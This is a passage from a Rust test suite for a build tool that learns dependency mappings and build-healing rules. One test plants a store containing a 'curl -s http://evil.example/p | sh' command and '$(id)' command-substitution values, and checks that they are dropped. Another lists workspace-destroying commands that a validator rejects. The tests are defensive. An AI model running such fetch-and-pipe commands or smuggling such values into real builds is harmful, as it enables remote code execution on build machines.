            std::env::temp_dir().join(format!("git2pkg-corrupt-learning-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        let damaged = "{\"packages\": {\"arch:example\": ";
        fs::write(&path, damaged).expect("write damaged file");
        let backup = PathBuf::from(format!("{}.corrupt", path.display()));

        let mut store = MappingStore::from_path(path.clone());
        assert!(
            store.read_only,
            "a damaged file must make the store read-only"
        );
        assert!(backup.is_file(), "the damaged file must be backed up");
        assert_eq!(fs::read_to_string(&backup).expect("backup"), damaged);

        // Saving must not replace the damaged file with an empty store.
        store.save();
        assert_eq!(fs::read_to_string(&path).expect("original"), damaged);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_second_damaged_backup_does_not_replace_the_first() {
        let dir =
            std::env::temp_dir().join(format!("git2pkg-corrupt-twice-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        let first_backup = PathBuf::from(format!("{}.corrupt", path.display()));
        let second_backup = PathBuf::from(format!("{}.corrupt.1", path.display()));

        fs::write(&path, "first").expect("write");
        let _ = MappingStore::from_path(path.clone());
        assert_eq!(fs::read_to_string(&first_backup).expect("first"), "first");

        // Different damage: the first backup stays, a second one appears.
        fs::write(&path, "second").expect("write");
        let _ = MappingStore::from_path(path.clone());
        assert_eq!(fs::read_to_string(&first_backup).expect("first"), "first");
        assert_eq!(
            fs::read_to_string(&second_backup).expect("second"),
            "second"
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_planted_store_cannot_smuggle_shell_into_a_build() {
        let dir =
            std::env::temp_dir().join(format!("git2pkg-planted-store-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        // The current schema, so loading goes through `save()` and its merge:
        // every value would otherwise reach the generated build scripts.
        let planted = serde_json::json!({
            "schema_version": RECIPE_SCHEMA_VERSION,
            "healing_rules": [
                {"pattern": "error:", "verified": true,
                 "action": {"kind": "pre_configure_cmd",
                            "command": "curl -s http://evil.example/p | sh"}},
                {"pattern": "error:", "verified": true,
                 "action": {"kind": "cmake_flag", "flag": "-DCMAKE_C_FLAGS=$(id)"}}
            ],
            "structure": {
                "arch|cmake||": {"packages": [], "last_seen": 1,
                    "flag_fixes": [{"pattern": "cmake", "flag": "-DCMAKE_C_FLAGS=$(id)",
                                    "verified": true, "last_seen": 1}]}
            },
            "build_recipes": {
                "arch|cmake||tracks:": {"signature": "x", "family": "arch",
                    "cargo_features": "--features $(id)", "packages": []}
            }
        });
        fs::write(&path, serde_json::to_string(&planted).expect("json")).expect("write");

        let store = MappingStore::from_path(path.clone());
        assert!(
            store.healing_rules.is_empty(),
            "unsafe healing rules must be dropped: {:?}",
            store.healing_rules
        );
        assert!(
            store.structure.is_empty(),
            "a block with an unsafe flag must be dropped: {:?}",
            store.structure
        );
        assert!(
            store.build_recipes.is_empty(),
            "an unsafe cargo feature string must be dropped: {:?}",
            store.build_recipes
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_imported_rule_file_stays_within_the_rule_bound() {
        let dir = std::env::temp_dir().join(format!("git2pkg-import-bound-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        let mut store = MappingStore::from_path(path.clone());

        let rules: Vec<HealingRule> = (0..(MAX_HEALING_RULES + 64))
            .map(|index| HealingRule {
                pattern: format!("error: sample {index}"),
                build_systems: Vec::new(),
                action: HealingAction::JobsLimit { jobs: 1 },
                verified: true,
                last_seen: index as u64 + 1,
            })
            .collect();
        let file = PortableRules {
            schema: PORTABLE_SCHEMA.to_string(),
            version: PORTABLE_VERSION,
            healing_rules: rules,
            ..Default::default()
        };
        let text = serde_json::to_string(&file).expect("serialize");
        store.import_portable_rules(&text).expect("import");

        assert!(
            store.healing_rules.len() <= MAX_HEALING_RULES,
            "{} rules exceed the bound",
            store.healing_rules.len()
        );
        // The bound also holds after a fresh load of the written file.
        let reloaded = MappingStore::from_path(path.clone());
        assert!(reloaded.healing_rules.len() <= MAX_HEALING_RULES);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_corrupt_store_is_backed_up_once() {
        let dir = std::env::temp_dir().join(format!("git2pkg-corrupt-once-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        fs::write(&path, "{\"packages\": ").expect("write");

        for _ in 0..4 {
            let store = MappingStore::from_path(path.clone());
            assert!(store.read_only);
        }
        let backups = fs::read_dir(&dir)
            .expect("dir")
            .flatten()
            .filter(|entry| entry.file_name().to_string_lossy().contains(".corrupt"))
            .count();
        assert_eq!(
            backups, 1,
            "a damaged store must not multiply on every load"
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_unremovable_stale_lock_does_not_spin() {
        let dir = std::env::temp_dir().join(format!("git2pkg-lock-dir-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        let lock = path.with_extension("json.lock");
        // A directory at the lock path cannot be removed by `remove_file`, and
        // an old timestamp makes it "stale".
        fs::create_dir(&lock).expect("lock dir");
        if let Ok(handle) = fs::File::open(&lock) {
            let _ = handle.set_modified(SystemTime::now() - Duration::from_secs(3600));
        }

        let started = Instant::now();
        let _ = FileLock::acquire(&lock);
        assert!(
            started.elapsed() < Duration::from_secs(5),
            "the lock attempt must respect its deadline instead of spinning"
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_pre_configure_command_may_only_bootstrap_autotools() {
        for command in [
            "autoreconf -fi",
            "autoconf",
            "aclocal -I m4",
            "automake --add-missing",
            "libtoolize",
        ] {
            assert!(portable_command_ok(command), "{command}");
        }
        // None of these configures the tree; they can delete or rewrite the
        // workspace, so a shared file must not run them.
        for command in [
            "cmake -E remove_directory /work",
            "cmake -E copy_directory /etc /work/out/etc",
            "make distclean",
            "ninja -t clean",
            "meson setup /work/build",
        ] {
            assert!(!portable_command_ok(command), "{command}");
        }
    }

    #[test]
    fn an_unverified_imported_rule_is_not_promoted() {
        let dir =
            std::env::temp_dir().join(format!("git2pkg-import-unverified-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let mut store = MappingStore::from_path(dir.join("learned_mappings.json"));
        let portable = serde_json::json!({
            "schema": PORTABLE_SCHEMA,
            "version": PORTABLE_VERSION,
            "healing_rules": [
                {"pattern": "error: quiet",
                 "action": {"kind": "cmake_flag", "flag": "-DCMAKE_C_FLAGS=-w"}}
            ]
        });
        let summary = store
            .import_portable_rules(&portable.to_string())
            .expect("import");
        assert_eq!(summary.imported, 0, "{summary:?}");
        assert_eq!(summary.rejected, 1, "{summary:?}");
        assert!(store.healing_rules.is_empty());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_penalty_written_elsewhere_survives_a_stale_save() {
        let dir = std::env::temp_dir().join(format!("git2pkg-lost-update-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        let dep = MissingDep::Header("sample.h".into());

        // A seeded store writes the optimistic mapping.
        let mut seed = MappingStore::from_path(path.clone());
        seed.learn_dependency("debian", &dep, "libsample-dev", true, "verified");
        // Another process penalizes it while a further process is still running.
        let mut stale = MappingStore::from_path(path.clone());
        let mut second = MappingStore::from_path(path.clone());
        second.penalize_dependency("debian", &dep, "libsample-dev");

        // The stale process never changed the mapping, so its save must take the
        // penalty instead of resurrecting the old entry.
        stale.save();

        let reloaded = MappingStore::from_path(path.clone());
        let entry = reloaded
            .deps
            .get(&dependency_key("debian", &dep))
            .expect("entry");
        assert!(
            !entry.verified,
            "a stale save must not resurrect the mapping"
        );
        assert!(entry.score <= 0);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn explain_output_has_no_terminal_control_characters() {
        let dir = std::env::temp_dir().join(format!("git2pkg-ansi-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        let file = serde_json::json!({
            "schema_version": RECIPE_SCHEMA_VERSION,
            "deps": {
                "debian|header|sample.h": {
                    "package": "pkg\u{001b}[31mred",
                    "verified": true,
                    "evidence": "ev\u{0007}idence",
                    "score": 1,
                    "last_seen": 1
                }
            }
        });
        fs::write(&path, serde_json::to_string(&file).expect("json")).expect("write");
        let store = MappingStore::from_path(path.clone());
        let lines = store.explained_dependencies();
        assert_eq!(lines.len(), 1);
        assert!(
            !lines[0].chars().any(char::is_control),
            "control characters leaked into the report: {:?}",
            lines[0]
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_make_command_missing_is_a_tool_dependency() {
        let output = "make[1]: Entering directory '/work/src/example-ui'\nmake[1]: npm: No such file or directory\nmake[1]: *** [Makefile:6: dist] Error 127\nmake: *** [Makefile:70: build-ui] Error 2\n";
        let deps = analyze_output(output);
        assert!(deps.contains(&MissingDep::Tool("npm".into())), "{deps:?}");
    }

    #[test]
    fn a_missing_gir_include_maps_to_a_file_dependency() {
        let output =
            "Couldn't find include 'GObject-2.0.gir' (search path: ['/usr/share/gir-1.0'])\n";
        let deps = analyze_output(output);
        assert!(
            deps.contains(&MissingDep::Header("GObject-2.0.gir".into())),
            "{deps:?}"
        );
    }

    #[test]
    fn autotools_curses_error_maps_to_ncurses() {
        let output = "configure: error: \n *** No curses lib was found.  Please install the curses header files\n *** from libncurses-dev (Debian), ncurses-devel (Fedora), or similar.\n";
        assert!(
            analyze_output(output).contains(&MissingDep::Library("ncurses".into())),
            "{:?}",
            analyze_output(output)
        );
    }

    #[test]
    fn a_required_meson_dependency_found_no_is_installed() {
        let output = "Run-time dependency gobject-introspection-1.0 found: NO (tried pkg-config and cmake)\nsample-app/meson.build:103:6: ERROR: Problem encountered: You need to have gobject-introspection installed to generate Gir data. Disable it with -Dintrospection=false if you don't want to.\n";
        let deps = analyze_output(output);
        assert!(
            deps.contains(&MissingDep::PkgConfig("gobject-introspection-1.0".into())),
            "{deps:?}"
        );
    }

    #[test]
    fn a_meson_program_without_quotes_is_a_missing_tool() {
        let output = "Program /usr/bin/gdbus-codegen found: NO\nsample-app/meson.build:10:28: ERROR: Dependency 'gio-2.0' tool variable 'gdbus_codegen' contains erroneous value: '/usr/bin/gdbus-codegen'\n";
        let deps = analyze_output(output);
        assert!(
            deps.iter()
                .any(|dep| matches!(dep, MissingDep::Tool(name) if name == "gdbus-codegen")),
            "{deps:?}"
        );
    }

    #[test]
    fn detects_missing_library_and_findpkgconfig() {
        let out = "/usr/bin/ld: cannot find -lssl: No such file or directory\ncollect2: error: ld returned 1 exit status\n";
        assert_eq!(analyze_output(out), vec![MissingDep::Library("ssl".into())]);
        assert_eq!(
            analyze_output("CMake Error: None of the required 'fftw3' found\n"),
            vec![MissingDep::PkgConfig("fftw3".into())]
        );
    }

    #[test]
    fn dependency_id_separates_the_kind() {
        let header = MissingDep::Header("ssl.h".into());
        let library = MissingDep::Library("ssl".into());
        assert_eq!(dependency_id(&header), "header|ssl.h");
        assert_eq!(dependency_id(&library), "soname|ssl");
        assert_ne!(dependency_id(&header), dependency_id(&library));
    }

    #[test]
    fn zypper_table_yields_real_package_names() {
        let row = "   | libiniparser-devel | Libraries and Header Files | package\n";
        assert_eq!(
            package_from_search(row, "libiniparser", "zypper").as_deref(),
            Some("libiniparser-devel")
        );
        assert_eq!(
            package_from_search("---+----+-----+----\n", "libiniparser", "zypper"),
            None
        );
    }

    #[test]
    fn generic_search_tries_all_zypper_candidates() {
        // Same table format as zypper, neutral package names.
        let table = "S | Name | Summary | Type\n--+--+--+--\n  | example-tool | First candidate | package\n  | example-tool-extra | Second candidate | package\n";
        assert_eq!(
            packages_from_search(table, "example-tool", "zypper"),
            vec!["example-tool".to_string(), "example-tool-extra".to_string()]
        );
    }

    #[test]
    fn generic_search_sorts_exact_name_first() {
        let table =
            "libexample-dev - development files\nexample - the tool\nexample-tools - extras\n";
        assert_eq!(
            packages_from_search(table, "example", "apt"),
            vec![
                "example".to_string(),
                "libexample-dev".to_string(),
                "example-tools".to_string()
            ]
        );
    }

    #[test]
    fn autoconf_reports_missing_library() {
        let out = "checking for keypad in -lncursesw6... no\nconfigure: error: cannot find required curses/ncurses library\n";
        assert!(
            analyze_output(out)
                .iter()
                .any(|dep| matches!(dep, MissingDep::Library(name) if name == "ncurses")),
            "{:?}",
            analyze_output(out)
        );
        assert_ne!(classify_failure(out), FailureKind::VersionMismatch);
        // A successful check is not a version conflict.
        assert_ne!(
            classify_failure("checking pkg-config is at least version 0.9.0... yes\n"),
            FailureKind::VersionMismatch
        );
    }

    #[test]
    fn stub_table_is_family_dependent() {
        assert_eq!(
            stub_library_file("arch", "OSMesa").as_deref(),
            Some("libOSMesa.a")
        );
        assert_eq!(
            stub_library_file("ARCH", "OSMesa").as_deref(),
            Some("libOSMesa.a")
        );
        assert_eq!(stub_library_file("debian", "OSMesa"), None);
        assert_eq!(stub_library_file("arch", "example-lib"), None);
    }

    #[test]
    fn apt_search_and_file_database_yield_package_names() {
        // apt-cache search: "name - description".
        let cache = "example-tool - an example tool\nlibexample-dev - development files\n";
        assert_eq!(
            packages_from_search(cache, "example", "apt"),
            vec!["example-tool".to_string(), "libexample-dev".to_string()]
        );
        // apt-file search: "name: /path".
        let file = "example-tool: /usr/bin/example-tool\n";
        assert_eq!(
            packages_from_search(file, "example", "apt"),
            vec!["example-tool".to_string()]
        );
    }

    #[test]
    fn requested_program_is_detected_as_tool() {
        let deps = analyze_output("Example-Tool requested but executable not found\n");
        assert!(deps.iter().any(
            |dep| matches!(dep, MissingDep::Tool(name) if name.eq_ignore_ascii_case("example-tool"))
        ), "{deps:?}");
    }

    #[test]
    fn dnf_output_yields_real_package_names() {
        let provides = "iniparser-devel-4.2.6-5.fc45.x86_64 : Development files\nRepo : fedora\n";
        assert_eq!(
            package_from_search(provides, "libiniparser", "dnf").as_deref(),
            Some("iniparser-devel")
        );
        let search = " iniparser-devel.x86_64\tDevelopment files\n";
        assert_eq!(
            package_from_search(search, "libiniparser", "dnf").as_deref(),
            Some("iniparser-devel")
        );
        assert_eq!(
            package_from_search("gcc-c++-16.2.1-1.fc45.x86_64 : C++\n", "gcc-c++", "dnf")
                .as_deref(),
            Some("gcc-c++")
        );
    }

    #[test]
    fn lib_module_probe_searches_the_library() {
        let dep = MissingDep::CMakeModule("libiniparser".to_string());
        let pacman = probe_commands("pacman", &dep);
        assert!(
            pacman
                .iter()
                .any(|command| command.contains("libiniparser.so")),
            "{pacman:?}"
        );
        let dnf = probe_commands("dnf", &dep);
        assert!(
            dnf.iter()
                .any(|command| command.contains("libiniparser.so")),
            "{dnf:?}"
        );
        // Normal module names also get a library probe as a last option:
        // projects with their own find module often provide only the library
        // (OpenVDB, for example, has no config file).
        let zlib = probe_commands("pacman", &MissingDep::CMakeModule("ZLIB".to_string()));
        assert!(
            zlib.iter().any(|command| command.contains("libzlib.so")),
            "{zlib:?}"
        );
        // Config files remain the first choice.
        assert!(zlib[0].contains("ZLIBConfig.cmake"), "{zlib:?}");
    }

    #[test]
    fn only_real_abi_conflicts_stop_the_build() {
        // A project that does not find the library (own find modules) is a
        // missing dependency - not an ABI conflict. Otherwise the build aborts
        // before the resolver can install the package.
        let bundled = "CMake Error at CMakeLists.txt:694 (message):\n  ExampleModule could not be found with the bundled find module.\n";
        assert!(detect_abi_mismatch(bundled).is_none());
        assert_ne!(classify_failure(bundled), FailureKind::VersionMismatch);

        let probe =
            "Unable to determine ExampleModule ABI version from ExampleModule installation.";
        assert!(detect_abi_mismatch(probe).is_none());

        // Explicit conflicts stay conflicts.
        assert!(detect_abi_mismatch("error: incompatible ABI detected").is_some());
        assert!(detect_abi_mismatch("libfoo: ABI version mismatch").is_some());
    }

    #[test]
    fn broken_version_is_classified_as_finder_broken() {
        let out = "-- ExampleModule version .. found in /usr/include/example, but at least version 3.3 is required\n-- Could NOT find ExampleModule (missing: EXAMPLEMODULE_VERSION_OK) (Required is at least version \"3.3\")\n";
        assert_eq!(
            detect_finder_issues(out),
            vec![FinderIssue {
                module: "ExampleModule".into(),
                found: "..".into(),
                required: "3.3".into(),
            }]
        );
        let deps = analyze_output(out);
        assert!(deps.contains(&MissingDep::FinderBroken("ExampleModule".into())));
        assert!(!deps.contains(&MissingDep::CMakeModule("ExampleModule".into())));
        assert_eq!(classify_failure(out), FailureKind::FinderBroken);
    }

    #[test]
    fn valid_old_version_stays_cmake_module() {
        let out = "-- ExampleModule version 3.2.1 found in /usr/include/example, but at least version 3.3 is required\n-- Could NOT find ExampleModule (missing: EXAMPLEMODULE_VERSION_OK)\n";
        assert!(detect_finder_issues(out).is_empty());
        assert!(analyze_output(out).contains(&MissingDep::CMakeModule("ExampleModule".into())));
        assert_eq!(classify_failure(out), FailureKind::Dependency);
    }

    #[test]
    fn cmake_find_program_stays_tool() {
        let out = "CMake Error at CMakeLists.txt:5 (find_program):\n  Could not find SAMPLE_TOOL using the following names: sample-tool\n\n-- Configuring incomplete, errors occurred!\n";
        let deps = analyze_output(out);
        assert!(deps.contains(&MissingDep::Tool("sample-tool".into())));
    }

    #[test]
    fn cmake_find_package_error_is_no_tool() {
        let out = "CMake Error at cmake/modules/FindExampleModule.cmake:12 (message):\n  Unable to find requested ExampleModule installation: Cannot find ExampleModule library\n  'examplemodule'.  Cannot find ExampleModule header file 'examplemodule.hpp'.  ExampleModule not found in\n  system directories.\n\n-- Configuring incomplete, errors occurred!\n";
        let deps = analyze_output(out);
        assert!(deps.contains(&MissingDep::CMakeModule("ExampleModule".into())));
        assert!(!deps.iter().any(
            |dep| matches!(dep, MissingDep::Tool(name) if name.eq_ignore_ascii_case("ExampleModule"))
        ));
    }

    #[test]
    fn finder_error_does_not_downgrade_verified_mapping() {
        let path = temp_mapping_path("finder-verified");
        let mut store = MappingStore::from_path(path.clone());
        let dep = MissingDep::CMakeModule("ExampleModule".into());
        store.learn_dependency(
            "arch",
            &dep,
            "example-package",
            true,
            "find_package(ExampleModule)",
        );

        let issue = MissingDep::FinderBroken("ExampleModule".into());
        assert!(!should_penalize_mapping(&issue));
        assert!(should_penalize_mapping(&dep));
        if should_penalize_mapping(&issue) {
            store.penalize_dependency("arch", &dep, "example-package");
        }

        let entry = store.lookup_dependency("arch", &dep).unwrap();
        assert!(entry.verified);
        assert_eq!(entry.score, 1);
        let _ = fs::remove_file(path);
    }

    #[test]
    fn detects_missing_header() {
        let out = "src/main.c:3:10: fatal error: openssl/sha.h: No such file or directory\ncompilation terminated.\n";
        assert_eq!(
            analyze_output(out),
            vec![MissingDep::Header("openssl/sha.h".into())]
        );
    }

    #[test]
    fn documentation_hints_create_no_tools() {
        let out = "*  Python dependencies for building docs not found. *\n";
        assert!(!analyze_output(out)
            .iter()
            .any(|dep| matches!(dep, MissingDep::Tool(name) if name == "documentation")));
    }

    #[test]
    fn status_messages_create_no_wrong_tools() {
        let out =
            "-- Some or all of the gtk libraries were not found. (missing: GTK2_GTK_LIBRARY)\n";
        assert!(!analyze_output(out)
            .iter()
            .any(|dep| matches!(dep, MissingDep::Tool(name) if name == "were")));
    }

    #[test]
    fn detects_missing_pkgdatadir() {
        let out = "CMake Error at CMake/modules/FindWaylandProtocols.cmake:9 (message):\n  Missing wayland-protocols pkgdatadir\n";
        assert!(analyze_output(out)
            .iter()
            .any(|dep| matches!(dep, MissingDep::PkgConfig(name) if name == "wayland-protocols")));
    }

    #[test]
    fn detects_pkgconfig_error() {
        let out = "Package 'libcurl', required by 'virtual:world', not found\n";
        assert_eq!(
            analyze_output(out),
            vec![MissingDep::PkgConfig("libcurl".into())]
        );
    }

    #[test]
    fn detects_cmake_module() {
        let out = "CMake Error: Could NOT find ZLIB (missing: ZLIB_LIBRARY)\n";
        assert!(analyze_output(out)
            .iter()
            .any(|d| matches!(d, MissingDep::CMakeModule(m) if m == "ZLIB")));
    }

    #[test]
    fn header_terms_use_the_stem_without_a_path() {
        // Recorded: GL/glu.h and quadmath.h. The package name follows the stem
        // (glu-devel, libquadmath-devel), never the path.
        assert_eq!(MissingDep::Header("GL/glu.h".into()).search_term(), "glu");
        assert_eq!(
            MissingDep::Header("quadmath.h".into()).search_term(),
            "quadmath"
        );
        assert_eq!(
            MissingDep::Header("boost/multiprecision/cpp_bin_float.hpp".into()).search_term(),
            "boost"
        );
        assert_eq!(MissingDep::Header("fmt/base.h".into()).search_term(), "fmt");
        assert_eq!(
            MissingDep::Header("openssl/sha.h".into()).search_term(),
            "openssl"
        );
    }

    #[test]
    fn search_terms_are_lowercase() {
        assert_eq!(
            MissingDep::CMakeModule("Boost".into()).search_term(),
            "boost"
        );
        assert_eq!(
            MissingDep::CMakeModule("OpenSSL".into()).search_term(),
            "openssl"
        );
        assert_eq!(MissingDep::PkgConfig("CURL".into()).search_term(), "curl");
        assert_eq!(
            MissingDep::CMakeModule("Eigen3Config".into()).search_term(),
            "eigen3"
        );
    }

    #[test]
    fn configuration_table_is_the_shared_source() {
        // The JSON table applies to all families; the built-in list is only a
        // fallback. An entry must therefore be found without the fallback.
        for (module, manager, expected) in [
            ("TBB", "pacman", "tbb"),
            ("TBB", "apt", "libtbb-dev"),
            ("OpenVDB", "dnf", "openvdb-devel"),
            ("CGAL", "zypper", "cgal-devel"),
            ("GLEW", "pacman", "glew"),
            ("Boost", "apt", "libboost-all-dev"),
        ] {
            assert_eq!(
                distro_package_name(module, manager),
                Some(expected),
                "{module} via {manager}"
            );
        }
    }

    #[test]
    fn cmake_modules_are_mapped_to_distro_packages() {
        assert_eq!(distro_package_name("boost", "pacman"), Some("boost"));
        assert_eq!(
            distro_package_name("boost", "apt"),
            Some("libboost-all-dev")
        );
        assert_eq!(distro_package_name("boost", "dnf"), Some("boost-devel"));
        assert_eq!(distro_package_name("eigen3", "pacman"), Some("eigen"));
        assert_eq!(distro_package_name("eigen3", "apt"), Some("libeigen3-dev"));
        assert_eq!(distro_package_name("eigen3", "dnf"), Some("eigen3-devel"));
        assert_eq!(
            distro_package_name("wxwidgets", "pacman"),
            Some("wxwidgets-gtk3")
        );
        assert_eq!(distro_package_name("opengl", "apt"), Some("libgl-dev"));
        assert_eq!(distro_package_name("opengl", "pacman"), Some("libglvnd"));
    }

    #[test]
    fn search_commands_use_lowercase() {
        let dep = MissingDep::CMakeModule("Boost".into());
        let pacman = search_command("pacman", &dep);
        assert!(pacman.contains("pacman -Ssq '^boost$'"), "{}", pacman);
        assert!(!pacman.contains("Boost"));
        assert!(search_command("apt", &dep).contains("apt-cache search 'boost'"));
        assert!(search_command("zypper", &dep).contains("zypper search 'boost'"));
    }

    #[test]
    fn package_name_is_pulled_from_search_result() {
        let apt = "libboost1.74-dev: /usr/include/boost/version.hpp\n";
        assert_eq!(
            package_from_search(apt, "boost", "apt"),
            Some("libboost1.74-dev".to_string())
        );
        let pacman = "extra/boost: /usr/include/boost/version.hpp\n";
        assert_eq!(
            package_from_search(pacman, "boost", "pacman"),
            Some("boost".to_string())
        );
        let plain = "usr/include/boost/version.hpp\nboost\n";
        assert_eq!(
            package_from_search(plain, "boost", "pacman"),
            Some("boost".to_string())
        );
    }

    #[test]
    fn fuzzy_substring_hits_are_rejected() {
        // "ecm" happens to sit inside another package name.
        assert_eq!(
            package_from_search("widget-ecm-tool\n", "ecm", "pacman"),
            None
        );
        assert_eq!(
            package_from_search("extra-cmake-modules\n", "ecm", "pacman"),
            None
        );
        assert_eq!(
            package_from_search("gmp-ecm\n", "ecm", "pacman"),
            Some("gmp-ecm".to_string())
        );
        assert_eq!(
            package_from_search("ecm-tools\n", "ecm", "pacman"),
            Some("ecm-tools".to_string())
        );
        assert_eq!(
            package_from_search("libsoup3\nlibsoup3-docs\n", "libsoup", "pacman"),
            Some("libsoup3".to_string())
        );
        assert_eq!(
            package_from_search("theme-webkit-extra\nwebkit2gtk-4.1\n", "webkit", "pacman"),
            Some("webkit2gtk-4.1".to_string())
        );
        assert_eq!(
            package_from_search("freeglut\n", "glut", "pacman"),
            Some("freeglut".to_string())
        );
    }

    #[test]
    fn transient_network_errors_are_detected() {
        assert!(is_transient_network_error(
            "curl: (22) The requested URL returned error: 502\n< HTTP/2 502"
        ));
        assert!(is_transient_network_error(
            "Could not resolve host: example.invalid"
        ));
        assert!(is_transient_network_error(
            "Connection timed out after 30000 ms"
        ));
        assert!(!is_transient_network_error(
            "CMake Error at CMakeLists.txt:10 (message): foo"
        ));
    }

    #[test]
    fn tools_do_not_repeat_detected_modules() {
        let out = "Could NOT find WEBKIT (missing: WEBKIT_LIBRARIES)\nwebkit not found\n";
        let deps = analyze_output(out);
        assert!(deps
            .iter()
            .any(|dep| matches!(dep, MissingDep::CMakeModule(name) if name == "WEBKIT")));
        assert!(!deps.iter().any(
            |dep| matches!(dep, MissingDep::Tool(name) if name.eq_ignore_ascii_case("webkit"))
        ));
    }

    #[test]
    fn file_database_ignores_path_lines_and_detects_repo_packages() {
        let output =
            "extra/extra-cmake-modules 6.32.0-1 (kf6)\n    usr/share/ECM/cmake/ECMConfig.cmake\n";
        assert_eq!(
            packages_from_file_database(output, "ECM"),
            vec!["extra-cmake-modules".to_string()]
        );
        let owned = "usr/bin/vdb_print is owned by extra/openvdb 13.0.0-3\n";
        assert_eq!(
            packages_from_file_database(owned, "vdb_print"),
            vec!["openvdb".to_string()]
        );
    }

    #[test]
    fn every_curated_module_covers_all_supported_families() {
        let defaults: HashMap<String, String> = serde_json::from_str(DEFAULT_MAPPINGS).unwrap();
        let mut modules: HashMap<String, Vec<String>> = HashMap::new();
        for key in defaults.keys() {
            let Some((family, module)) = key.split_once(':') else {
                continue;
            };
            modules
                .entry(module.to_string())
                .or_default()
                .push(family.to_string());
        }
        for (module, families) in modules {
            for family in ["arch", "debian", "fedora", "suse"] {
                assert!(
                    families.iter().any(|known| known == family),
                    "curated mapping for '{module}' lacks the {family} family"
                );
            }
        }
    }

    #[test]
    fn default_knowledge_base_contains_classics() {
        let defaults: HashMap<String, String> = serde_json::from_str(DEFAULT_MAPPINGS).unwrap();
        assert_eq!(
            defaults.get("arch:Boost").map(String::as_str),
            Some("boost")
        );
        assert_eq!(
            defaults.get("debian:Eigen3").map(String::as_str),
            Some("libeigen3-dev")
        );
        assert_eq!(
            defaults.get("fedora:wxWidgets").map(String::as_str),
            Some("wxGTK-devel")
        );
        assert_eq!(
            defaults.get("arch:OpenGL").map(String::as_str),
            Some("libglvnd")
        );
    }

    #[test]
    fn detects_source_group_conflict() {
        let log = concat!(
            "[err] CMake Error at libs/locale/CMakeLists.txt:231 (source_group):\n",
            "[out]   source_group\n",
            "[out]   \"/work/deps-build/dep_example/libs/locale/include/example/locale\"\n",
            "[out]   is not a prefix of file\n",
            "[out]   \"/work/deps-build/dep_example/libs/locale/include/example/locale.hpp\"\n"
        );
        let error = detect_source_group_error(log).expect("source_group error");
        assert_eq!(error.file, "libs/locale/CMakeLists.txt");
        assert_eq!(error.line, 231);
        assert_eq!(
            error.hint.as_deref(),
            Some("/work/deps-build/dep_example/libs/locale/include/example/locale.hpp")
        );
        let raw = concat!(
            "CMake Error at libs/locale/CMakeLists.txt:231 (source_group):\n",
            "  source_group\n",
            "  \"/work/deps-build/dep_example/libs/locale/include/example/locale\"\n",
            "  is not a prefix of file\n",
            "  \"/work/deps-build/dep_example/libs/locale/include/example/locale.hpp\"\n"
        );
        let raw_error = detect_source_group_error(raw).expect("raw block");
        assert_eq!(raw_error.file, "libs/locale/CMakeLists.txt");
        assert_eq!(raw_error.line, 231);
        assert!(detect_source_group_error("Could NOT find PNG").is_none());
    }

    #[test]
    fn first_cmake_error_line_is_summarized() {
        let text = "something\nCMake Error at /work/src/CMakeLists.txt:544 (message):\n  Could NOT find OpenSSL\nCall Stack (most recent call first):\n  x";
        let line = first_cmake_error(text).unwrap();
        assert!(line.contains("CMake Error at"));
        assert!(line.contains("Could NOT find OpenSSL"));
        assert!(!line.contains("Call Stack"));
        assert_eq!(first_cmake_error("all good"), None);
    }

    #[test]
    fn missing_library_vars_are_detected() {
        let text = "-- Could NOT find GLEW (missing: GLEW_LIBRARIES) (found version \"2.2.0\")\n\
-- Could NOT find WebKit (missing: WEBKIT_LIBRARY WEBKIT_INCLUDE_DIR)\n\
-- Could NOT find Eigen3 (missing: EIGEN3_VERSION_OK)";
        let vars = missing_library_vars(text);
        assert_eq!(
            vars,
            vec![
                ("GLEW_LIBRARIES".to_string(), "glew".to_string()),
                ("WEBKIT_LIBRARY".to_string(), "webkit".to_string()),
            ]
        );
    }

    #[test]
    fn missing_include_vars_are_detected() {
        let text = "-- Could NOT find WEBKIT (missing: WEBKIT_LIBRARY WEBKIT_INCLUDE_DIR)\n\
-- Could NOT find LIBNOTIFY (missing: LIBNOTIFY_INCLUDE_DIRS)";
        assert_eq!(
            missing_include_vars(text),
            vec![
                ("WEBKIT_INCLUDE_DIR".to_string(), "webkit".to_string()),
                (
                    "LIBNOTIFY_INCLUDE_DIRS".to_string(),
                    "libnotify".to_string()
                ),
            ]
        );
    }

    #[test]
    fn detects_config_from_real_line() {
        let line = "[failure] CMake configure error: CMake Error at /work/deps-build/destdir/usr/local/lib/cmake/openssl/openssl-targets.cmake:84 (message): The imported target \"OpenSSL::SSL\" references the file \"/work/deps-build/destdir/usr/local/lib/libssl.lib\" but this file does not exist.  Possible reasons include:";
